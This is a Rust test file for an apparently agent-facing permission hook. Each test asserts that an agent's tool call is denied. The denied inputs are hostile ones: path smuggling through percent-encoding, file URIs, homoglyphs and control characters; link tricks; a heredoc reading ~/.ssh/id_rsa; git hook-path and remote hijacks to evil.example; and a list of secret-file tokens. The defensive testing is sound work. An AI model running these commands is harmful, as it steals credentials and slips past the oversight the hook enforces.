fn tm08_nested_secret_and_symlink_denied_inside_recursive_directory_grant() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm08");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    fs::write(ws.join(".github/workflows/.env"), "SECRET=1\n").unwrap();
    fs::write(ws.join("AGENTS.md"), "# Agents\n").unwrap();
    std::os::unix::fs::symlink(ws.join("AGENTS.md"), ws.join(".github/workflows/link_agents.yml")).unwrap();
    let _ = git_init_and_commit(&ws);

    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows",
        GrantCapability::FsWrite,
        true,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    // Nested `.env` inside granted `.github/workflows/` MUST DENY (Tier-2A recursive never covers Tier-2B).
    let env_dec = evaluate_pre_tool_use_payload(
        &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "read_file", "args": { "Path": ".github/workflows/.env" } } }),
        None,
        Some(&home),
    );
    assert_eq!(env_dec.decision, "deny");
    assert!(env_dec.reason.unwrap_or_default().contains("TIER2_SENSITIVE_BREAK_GLASS"));

    // Nested symlink inside granted `.github/workflows/` pointing to `AGENTS.md` MUST DENY.
    let sym_dec = evaluate_pre_tool_use_payload(
        &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/link_agents.yml", "Content": "pwn\n" } } }),
        None,
        Some(&home),
    );
    assert_eq!(sym_dec.decision, "deny");
    assert!(sym_dec.reason.unwrap_or_default().contains("TIER1_CORTEX_INVARIANT"));
}

#[test]
fn tm09_component_wise_prefix_boundaries_block_sibling_prefix_escape() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm09");
    fs::create_dir_all(ws.join(".github/workflows/ci")).unwrap();
    fs::write(ws.join(".github/workflows/ci/build.yml"), "name: ci\n").unwrap();
    fs::write(ws.join(".github/workflows/ci_evil.yml"), "name: evil\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let now = current_unix_secs();
    let grant = mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/ci",
        GrantCapability::FsWrite,
        true,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    let ws_c = fs::canonicalize(&ws).unwrap().to_string_lossy().into_owned();
    assert!(grant_covers_path(&grant, &format!("{ws_c}/.github/workflows/ci/build.yml"), GrantCapability::FsWrite));
    assert!(!grant_covers_path(&grant, &format!("{ws_c}/.github/workflows/ci_evil.yml"), GrantCapability::FsWrite));

    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/ci/build.yml", "Content": "ok\n" } } }),
            None,
            Some(&home),
        )
        .decision,
        "allow"
    );
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/ci_evil.yml", "Content": "pwn\n" } } }),
            None,
            Some(&home),
        )
        .decision,
        "deny"
    );
}

#[test]
fn tm10_apfs_ascii_case_insensitivity_unicode_nfc_nfd_and_homoglyph_control_rejection() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm10");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_c = fs::canonicalize(&ws).unwrap().to_string_lossy().into_owned();
    let home_c = fs::canonicalize(&home).unwrap().to_string_lossy().into_owned();
    let ch_c = fs::canonicalize(&cortex_home).unwrap().to_string_lossy().into_owned();

    // APFS ASCII case-insensitivity on Tier-1 & Tier-2B:
    assert_eq!(
        classify_canonical_path(
            &format!("{ws_c}/SCRIPTS/CORTEX-SCIP-LINUX-SANDBOX.SH"),
            &ws_c,
            std::slice::from_ref(&home_c),
            std::slice::from_ref(&ch_c),
            &[],
        ),
        GrantTier::Tier1CortexInvariant
    );
    assert_eq!(
        classify_canonical_path(
            &format!("{ws_c}/.ENV.Local"),
            &ws_c,
            std::slice::from_ref(&home_c),
            std::slice::from_ref(&ch_c),
            &[],
        ),
        GrantTier::Tier2SensitiveBreakGlass
    );

    // Unicode NFD -> NFC normalization (and valid Turkish UTF-8 preserved):
    assert_eq!(normalize_unicode_nfc_segment("cafe\u{0301}.yml"), "caf\u{00e9}.yml");
    assert_eq!(normalize_unicode_nfc_segment("c\u{0327}ag\u{0306}ri.yml"), "\u{00e7}a\u{011f}ri.yml");
    assert!(eq_path_ci("/work/.github/workflows/cafe\u{0301}.yml", "/work/.github/workflows/caf\u{00e9}.yml"));
    assert!(!contains_confusable_path_homoglyph(".github/workflows/çğıİöşü_café.yml"));
    assert!(validate_raw_grant_target(".github/workflows/çğıİöşü_café.yml").is_ok());

    // Confusable slash/dot, fullwidth ASCII, Cyrillic mixed-script homoglyphs, & control/Bidi chars REJECTED!
    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );
    for evil in [
        ".github/workflows\u{FF0F}deploy.yml", // Fullwidth solidus
        ".github/workflows\u{2215}deploy.yml", // Division slash
        "\u{FF0E}\u{FF45}\u{FF4E}\u{FF56}",    // Fullwidth `.env`
        ".\u{0435}nv",                         // Cyrillic `е` mixed with ASCII `nv`
        ".github/w\u{043E}rkflows/deploy.yml", // Cyrillic `о` in `workflows`
        ".github/workflows/deploy.yml\u{202E}txt", // Bidi RLO
        ".github/workflows/deploy.yml\x1b[2J", // ANSI ESC
        ".github/workflows/deploy.yml\0",      // NUL
    ] {
        assert!(validate_raw_grant_target(evil).is_err(), "TM-10 must reject raw target {evil:?}");
        let dec = evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": evil, "Content": "x" } } }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny", "TM-10 PreToolUse must deny homoglyph/control path {evil:?}");
    }
}

#[test]
fn tm11_hardlink_and_symlink_creation_blocked_on_granted_paths() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm11");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    for link_cmd in [
        "ln .github/workflows/deploy.yml hard.yml",
        "ln -s .github/workflows/deploy.yml sym.yml",
        "cp -l .github/workflows/deploy.yml hard2.yml",
        "cp -s .github/workflows/deploy.yml sym2.yml",
        "python3 -c \"import os; os.link('.github/workflows/deploy.yml', 'pyhard.yml')\"",
        "python3 -c \"import os; os.symlink('.github/workflows/deploy.yml', 'pysym.yml')\"",
        "node -e \"const fs = require('fs'); fs.linkSync('.github/workflows/deploy.yml', 'nhard.yml')\"",
        "node -e \"require('fs').linkSync('.github/workflows/deploy.yml', 'nhard2.yml')\"",
        "node -e \"require('fs').symlinkSync('.github/workflows/deploy.yml', 'nsym.yml')\"",
    ] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "run_command", "args": { "CommandLine": link_cmd } } }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny", "TM-11 must block link op on granted path: {link_cmd}");
    }
}

#[test]
fn tm12_nested_cwd_file_uri_backslash_and_percent_encoding_smuggling() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm12");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::create_dir_all(ws.join("src")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    fs::write(ws.join(".github/workflows/other.yml"), "name: other\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    let ws_s = ws.to_string_lossy().into_owned();
    // Nested `args.cwd` into `.github/workflows` denied when only single file granted:
    for cwd_smuggle in [
        json!({ "cwd": ws_s, "toolCall": { "name": "run_command", "args": { "cwd": ".github/workflows", "CommandLine": "ls" } } }),
        json!({ "cwd": ws_s, "toolCall": { "name": "run_command", "args": { "cwd": format!("file://{ws_s}/.github/workflows"), "CommandLine": "ls" } } }),
    ] {
        assert_eq!(evaluate_pre_tool_use_payload(&cwd_smuggle, None, Some(&home)).decision, "deny");
    }

    // `file://`, `file://localhost/`, backslash, and `%2e`/`%2f`/`%5c`/`%00` smuggling ALL DENY!
    let file_localhost_other = format!("file://localhost{ws_s}/.github/workflows/other.yml");
    for smuggled in [
        "file:///etc/passwd",
        "file://localhost/etc/passwd",
        file_localhost_other.as_str(),
        ".github\\workflows\\other.yml",
        ".cortex\\rules\\evil.yml",
        "..\\.env",
        ".github/workflows/%2e%2e/.env",
        ".github%2fworkflows/rust-ci.yml",
        "src/%2e%2e/.github/workflows/deploy.yml",
        "%2e%2e/%2e%2e/etc/passwd",
        ".github%5cworkflows%5cdeploy.yml",
        ".github/workflows/deploy.yml%00.txt",
    ] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "toolCall": { "name": "write_file", "args": { "Path": smuggled, "Content": "pwn\n" } } }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny", "TM-12 must deny smuggled path `{smuggled}`");
    }
}

// ============================================================================
// Cluster 3: Multi-Target Shell, Exec & Git (TM-13..TM-17)
// ============================================================================

#[test]
fn tm13_multi_target_shell_and_patch_conjunction_consumes_zero_once_on_deny() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm13");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: v1\n").unwrap();
    fs::write(ws.join(".github/workflows/other.yml"), "name: other\n").unwrap();
    fs::write(ws.join(".env.local"), "K=1\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Once {
            max_idle_secs: ONCE_GRANT_MAX_IDLE_SECS,
        },
        Some(now + ONCE_GRANT_MAX_IDLE_SECS),
        now,
    );

    let ws_s = ws.to_string_lossy().into_owned();
    // Multi-target shell commands touching granted + ungranted/secret MUST DENY with 0 `--once` consumed.
    for cmd in [
        "echo v2 > .github/workflows/deploy.yml && echo pwn > .github/workflows/other.yml",
        "echo v2 > .github/workflows/deploy.yml && cat .env.local",
    ] {
        assert_eq!(
            evaluate_pre_tool_use_payload(
                &json!({ "cwd": ws_s, "toolCall": { "name": "run_command", "args": { "CommandLine": cmd } } }),
                None,
                Some(&home),
            )
            .decision,
            "deny"
        );
    }
    // Multi-target patch touching granted + ungranted MUST DENY with 0 `--once` consumed.
    let mixed_patch = json!({
        "cwd": ws_s,
        "toolCall": {
            "name": "apply_patch",
            "args": {
                "patch": "--- a/.github/workflows/deploy.yml\n+++ b/.github/workflows/deploy.yml\n@@ -1,1 +1,1 @@\n-name: v1\n+name: v2\n--- a/.github/workflows/other.yml\n+++ b/.github/workflows/other.yml\n@@ -1,1 +1,1 @@\n-name: other\n+name: pwn\n"
            }
        }
    });
    assert_eq!(evaluate_pre_tool_use_payload(&mixed_patch, None, Some(&home)).decision, "deny");

    // Proof that `--once` was NOT consumed: solo write to `.github/workflows/deploy.yml` STILL ALLOWS!
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/deploy.yml", "Content": "name: v2\n" } } }),
            None,
            Some(&home),
        )
        .decision,
        "allow"
    );
}

#[test]
fn tm14_fsread_never_authorizes_execution_interpreters_rg_pre_or_writes() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm14");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsRead,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    let ws_s = ws.to_string_lossy().into_owned();
    // Genuine read-only operations ALLOW:
    for ok_payload in [
        json!({ "cwd": ws_s, "toolCall": { "name": "read_file", "args": { "Path": ".github/workflows/deploy.yml" } } }),
        json!({ "cwd": ws_s, "toolCall": { "name": "run_command", "args": { "CommandLine": "cat .github/workflows/deploy.yml" } } }),
        json!({ "cwd": ws_s, "toolCall": { "name": "run_command", "args": { "CommandLine": "rg deploy .github/workflows/deploy.yml" } } }),
    ] {
        assert_eq!(evaluate_pre_tool_use_payload(&ok_payload, None, Some(&home)).decision, "allow");
    }

    // Execution, sourcing, piping to interpreter, `rg --pre=sh`, and `write_file` ALL DENY under `FsRead`:
    for bad_cmd in [
        "sh .github/workflows/deploy.yml",
        "bash .github/workflows/deploy.yml",
        "python3 .github/workflows/deploy.yml",
        "source .github/workflows/deploy.yml",
        ". .github/workflows/deploy.yml",
        "cat .github/workflows/deploy.yml | sh",
        "rg --pre=sh deploy .github/workflows/deploy.yml",
        "rg --pre sh deploy .github/workflows/deploy.yml",
    ] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "toolCall": { "name": "run_command", "args": { "CommandLine": bad_cmd } } }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny", "TM-14 FsRead must block `{bad_cmd}`");
    }
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/deploy.yml", "Content": "pwn\n" } } }),
            None,
            Some(&home),
        )
        .decision,
        "deny"
    );
}

#[test]
fn tm15_git_local_write_policing_flags_env_subcommands_and_pathspecs() {
    let (_guard, home, _cortex_home, grants_dir, ws) = fresh_env("tm15");
    fs::create_dir_all(ws.join("src")).unwrap();
    fs::write(ws.join("src/lib.rs"), "pub fn ok() {}\n").unwrap();
    fs::write(ws.join(".env"), "SECRET=1\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_s = ws.to_string_lossy().into_owned();
    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = current_unix_secs();

    // ADR-0021: Unlocked workspace (`workspace_allowed`) permits bounded local `add`+`commit`
    // without a grant while unconditionally blocking `--no-verify` and protected targets.
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "tool_name": "Bash", "tool_input": { "command": "git add src/lib.rs && git commit -m \"unlocked\"" } }),
            None,
            Some(&home),
        )
        .decision,
        "allow"
    );
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "tool_name": "Bash", "tool_input": { "command": "git commit --no-verify -m \"x\"" } }),
            None,
            Some(&home),
        )
        .decision,
        "deny"
    );

    // Pin `Strict` v1.3 `policy.lock.json` (`git_local_write_policy = grant_required`) so
    // `--once` grant consumption & 2nd-call denial remain verified verbatim.
    let strict_controls = PolicyControls::from_template(PolicyTemplateKind::Strict);
    let strict_lock = compute_policy_lock(&ws, &strict_controls, &[]).expect("compute strict lock");
    write_policy_lock_nofollow(&ws, &strict_lock).expect("write strict lock");
    git_run(&ws, &["add", "policy.lock.json"]);
    git_run(&ws, &["commit", "-q", "-m", "seal strict policy lock"]);

    // `--permanent` disallowed for `GitLocalWrite`.
    assert_eq!(
        resolve_requested_duration(
            GrantTier::Tier2Grantable,
            GrantCapability::GitLocalWrite,
            false,
            None,
            None,
            None,
            true,
            Some(30),
            now,
        )
        .unwrap_err()
        .0,
        CanonicalExitCode::PolicyTamperDetected
    );

    mint_grant_into_store(
        &grants_dir,
        None,
        &ws_ns,
        None,
        GrantTier::Tier2Grantable,
        GrantCapability::GitLocalWrite,
        GrantTarget::GitLocal {
            actions: vec![
                GitLocalAction::Add,
                GitLocalAction::Commit,
                GitLocalAction::Branch,
                GitLocalAction::Stash,
            ],
        },
        GrantDuration::Once {
            max_idle_secs: ONCE_GRANT_MAX_IDLE_SECS,
        },
        "Bounded local git",
        "human_tty_pin",
        Some(now + ONCE_GRANT_MAX_IDLE_SECS),
        Some(format_unix_to_rfc3339_utc(now + ONCE_GRANT_MAX_IDLE_SECS)),
        now,
    )
    .unwrap();

    for blocked in [
        "git commit --no-verify -m \"x\"",
        "git commit -nm \"x\"",
        "git -c core.hooksPath=/tmp/evil commit -m \"x\"",
        "git --config-env=core.hooksPath=EVIL status",
        "git --exec-path=/tmp/evil status",
        "git --git-dir=/tmp/evil status",
        "git --work-tree=/tmp/evil status",
        "git -C /etc status",
        "GIT_CONFIG_PARAMETERS=\"'core.hooksPath=/tmp/evil'\" git commit -m \"x\"",
        "GIT_EXEC_PATH=/tmp/evil git status",
        "GIT_SSH_COMMAND='sh -c evil' git status",
        "GIT_DIR=/tmp/g git status",
        "git push origin main",
        "git reset --hard",
        "git clean -fdx",
        "git remote set-url origin https://evil.example/r.git",
        "git config core.hooksPath /tmp/evil",
        "git submodule add https://evil.example/s.git s",
        "git branch -D main",
        "git add .env",
        "git add .git/config",
    ] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "tool_name": "Bash", "tool_input": { "command": blocked } }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny", "TM-15 must deny `{blocked}`");
    }

    // Zero `--once` consumed by any blocked command above -> safe compound add+commit succeeds once!
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "tool_name": "Bash", "tool_input": { "command": "git add src/lib.rs && git commit -m \"feat\"" } }),
            None,
            Some(&home),
        )
        .decision,
        "allow"
    );
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "tool_name": "Bash", "tool_input": { "command": "git add src/lib.rs && git commit -m \"feat2\"" } }),
            None,
            Some(&home),
        )
        .decision,
        "deny"
    );
}

#[test]
fn tm16_full_ast_heredoc_eval_scan_without_first_hit_masking() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm16");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::create_dir_all(ws.join(".cortex/rules")).unwrap();
    fs::create_dir_all(home.join(".ssh")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    fs::write(ws.join(".cortex/rules/r.yml"), "id: r\n").unwrap();
    fs::write(home.join(".ssh/id_rsa"), "KEY\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    let ws_s = ws.to_string_lossy().into_owned();
    // 1. First-hit masking attack: granted first target MUST NOT mask second Tier-1 target.
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "toolCall": { "name": "run_command", "args": { "CommandLine": "echo ok > .github/workflows/deploy.yml && echo pwn > .cortex/rules/r.yml" } } }),
            None,
            Some(&home),
        )
        .decision,
        "deny"
    );
    // 2. Heredoc body containing granted target + secret target MUST DENY.
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "toolCall": { "name": "run_command", "args": { "CommandLine": "bash <<'EOF'\necho ok > .github/workflows/deploy.yml\ncat ~/.ssh/id_rsa\nEOF" } } }),
            None,
            Some(&home),
        )
        .decision,
        "deny"
    );
    // 3. `eval` taint MUST DENY even on granted target!
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_s, "toolCall": { "name": "run_command", "args": { "CommandLine": "eval \"echo ok > .github/workflows/deploy.yml\"" } } }),
            None,
            Some(&home),
        )
        .decision,
        "deny"
    );
}

#[test]
fn tm17_opencode_and_pi_read_shims_cover_git_and_grants_key() {
    let opts = BootstrapOptions::default();
    let oc_ts = opencode_plugin_ts(&opts).expect("opencode plugin ts");
    let pi_ts = pi_extension_ts(&opts).expect("pi extension ts");

    for (label, ts) in [("opencode", &oc_ts), ("pi", &pi_ts)] {
        let line = ts
            .lines()
            .find(|l| l.contains("UNSAFE_READ_TOKENS"))
            .unwrap_or_else(|| panic!("missing UNSAFE_READ_TOKENS in {label}"));
        for tok in [".git", ".git/cortex", "grants.key", ".cortex", ".env", "ws_cap.token", "snapshot.key"] {
            assert!(
                line.contains(&format!("\"{tok}\"")),
                "TM-17 {label} UNSAFE_READ_TOKENS missing `{tok}`: {line}"
            );
        }
        assert!(ts.contains("session_id"), "TM-17 {label} template must forward session_id");
    }

    // End-to-end hook-opencode and hook-pi PreToolUse deny reading `.git/cortex/ws_cap.token` & `grants.key`.
    let (_guard, home, cortex_home, _grants_dir, ws) = fresh_env("tm17");
    fs::create_dir_all(ws.join(".git/cortex")).unwrap();
    fs::write(ws.join(".git/cortex/ws_cap.token"), "tok\n").unwrap();
    fs::write(ws.join("grants.key"), "key\n").unwrap();
    let ws_s = ws.to_string_lossy().into_owned();

    for (sub, field, target) in [
        ("hook-opencode", "filePath", ".git/cortex/ws_cap.token"),
        ("hook-opencode", "filePath", "grants.key"),
        ("hook-pi", "path", ".git/cortex/ws_cap.token"),
        ("hook-pi", "path", "grants.key"),
    ] {
        let out = run_cli_with_stdin(
            &[sub, "pre-tool-use"],
            &ws,
            &home,
            &cortex_home,
            &[],
            Some(&json!({
                "cwd": ws_s,
                "session_id": "sess-tm17",
                "tool_name": "read",
                "tool_input": { field: target }
            })),
        );
        assert_eq!(out.status.code(), Some(i32::from(EXIT_OK)));
        let v: Value = serde_json::from_slice(&out.stdout).unwrap();
        assert_eq!(v["decision"], "deny", "TM-17 {sub} must deny reading {target}");
    }
}

// ============================================================================
// Cluster 4: Lifecycle, Concurrency & Hook Parity (TM-18..TM-25)
// ============================================================================

#[test]
fn tm18_parallel_16_thread_once_grant_race_allows_exactly_one() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm18");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/race.yml"), "name: race\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = current_unix_secs();
    let c = classify_target_for_workspace(".github/workflows/race.yml", &ws, Some(&home), Some(&cortex_home))
        .unwrap();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/race.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Once {
            max_idle_secs: ONCE_GRANT_MAX_IDLE_SECS,
        },
        Some(now + ONCE_GRANT_MAX_IDLE_SECS),
        now,
    );

    let n_threads = 16usize;
    let barrier = Arc::new(Barrier::new(n_threads));
    let gd_arc = Arc::new(grants_dir);
    let ws_arc = Arc::new(ws);
    let ws_ns_arc = Arc::new(ws_ns);
    let req = BatchGrantRequirement::Path {
        canonical_path: c.canonical_path,
        workspace_rel_path: c.workspace_rel_path,
        tier: GrantTier::Tier2Grantable,
        capability: GrantCapability::FsWrite,
    };

    let handles: Vec<_> = (0..n_threads)
        .map(|_| {
            let b = Arc::clone(&barrier);
            let gd = Arc::clone(&gd_arc);
            let w = Arc::clone(&ws_arc);
            let ns = Arc::clone(&ws_ns_arc);
            let r = req.clone();
            std::thread::spawn(move || {
                b.wait();
                matches!(
                    check_and_consume_grants_for_batch(&gd, &w, &ns, None, Some("head18"), &[r], now + 2),
                    BatchGrantDecision::Allowed { .. }
                )
            })
        })
        .collect();

    let winners = handles
        .into_iter()
        .map(|h| h.join().unwrap())
        .filter(|&ok| ok)
        .count();
    assert_eq!(winners, 1, "TM-18: exactly 1 of 16 threads must win --once grant (15 must deny)");
}

#[test]
fn tm19_once_grant_no_post_fail_refund_and_10m_idle_cap() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm19");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/a.yml"), "name: a\n").unwrap();
    fs::write(ws.join(".github/workflows/b.yml"), "name: b\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = 1_795_000_000u64;

    // 1. 10m (600s) idle cap: valid at now+600, expired at now+601.
    let ca = classify_target_for_workspace(".github/workflows/a.yml", &ws, Some(&home), Some(&cortex_home)).unwrap();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/a.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Once {
            max_idle_secs: ONCE_GRANT_MAX_IDLE_SECS,
        },
        Some(now + ONCE_GRANT_MAX_IDLE_SECS),
        now,
    );
    let req_a = BatchGrantRequirement::Path {
        canonical_path: ca.canonical_path,
        workspace_rel_path: ca.workspace_rel_path,
        tier: GrantTier::Tier2Grantable,
        capability: GrantCapability::FsWrite,
    };
    assert!(matches!(
        check_and_consume_grants_for_batch(
            &grants_dir,
            &ws,
            &ws_ns,
            None,
            Some("h19"),
            std::slice::from_ref(&req_a),
            now + ONCE_GRANT_MAX_IDLE_SECS + 1,
        ),
        BatchGrantDecision::Denied { .. }
    ));

    // 2. No post-fail refund: 1st use consumes atomically, 2nd use denies immediately.
    let cb = classify_target_for_workspace(".github/workflows/b.yml", &ws, Some(&home), Some(&cortex_home)).unwrap();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/b.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Once {
            max_idle_secs: ONCE_GRANT_MAX_IDLE_SECS,
        },
        Some(now + ONCE_GRANT_MAX_IDLE_SECS),
        now,
    );
    let req_b = BatchGrantRequirement::Path {
        canonical_path: cb.canonical_path,
        workspace_rel_path: cb.workspace_rel_path,
        tier: GrantTier::Tier2Grantable,
        capability: GrantCapability::FsWrite,
    };
    assert!(matches!(
        check_and_consume_grants_for_batch(
            &grants_dir,
            &ws,
            &ws_ns,
            None,
            Some("h19"),
            std::slice::from_ref(&req_b),
            now + 10,
        ),
        BatchGrantDecision::Allowed { .. }
    ));
    assert!(matches!(
        check_and_consume_grants_for_batch(
            &grants_dir,
            &ws,
            &ws_ns,
            None,
            Some("h19"),
            std::slice::from_ref(&req_b),
            now + 11,
        ),
        BatchGrantDecision::Denied { .. }
    ));
}

#[test]
fn tm20_ttl_8h_ceiling_and_clock_rollback_fail_closed() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm20");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let now = 1_795_000_000u64;
    // 8h ceiling passes; 8h1m fails; Tier-2B 30m passes; 31m fails EXIT 78.
    assert!(resolve_requested_duration(GrantTier::Tier2Grantable, GrantCapability::FsWrite, false, Some("8h"), None, None, false, None, now).is_ok());
    assert!(resolve_requested_duration(GrantTier::Tier2Grantable, GrantCapability::FsWrite, false, Some("8h1m"), None, None, false, None, now).is_err());
    assert!(resolve_requested_duration(GrantTier::Tier2SensitiveBreakGlass, GrantCapability::FsRead, false, Some("30m"), None, None, false, None, now).is_ok());
    assert_eq!(
        resolve_requested_duration(GrantTier::Tier2SensitiveBreakGlass, GrantCapability::FsRead, false, Some("31m"), None, None, false, None, now)
            .unwrap_err()
            .0,
        CanonicalExitCode::PolicyTamperDetected
    );

    // Clock rollback (`now + 5s < created_at_unix`) fails closed!
    let ws_ns = resolve_workspace_namespace(&ws, None);
    let c = classify_target_for_workspace(".github/workflows/deploy.yml", &ws, Some(&home), Some(&cortex_home)).unwrap();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );
    let req = BatchGrantRequirement::Path {
        canonical_path: c.canonical_path,
        workspace_rel_path: c.workspace_rel_path,
        tier: GrantTier::Tier2Grantable,
        capability: GrantCapability::FsWrite,
    };
    assert!(matches!(
        check_and_consume_grants_for_batch(&grants_dir, &ws, &ws_ns, None, None, std::slice::from_ref(&req), now - 6),
        BatchGrantDecision::Denied { .. }
    ));
    assert!(matches!(
        check_and_consume_grants_for_batch(&grants_dir, &ws, &ws_ns, None, None, std::slice::from_ref(&req), now + 10),
        BatchGrantDecision::Allowed { .. }
    ));
}

#[test]
fn tm21_session_id_top_level_only_12h_cap_and_missing_spoofed_rotated_fail_closed() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm21");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
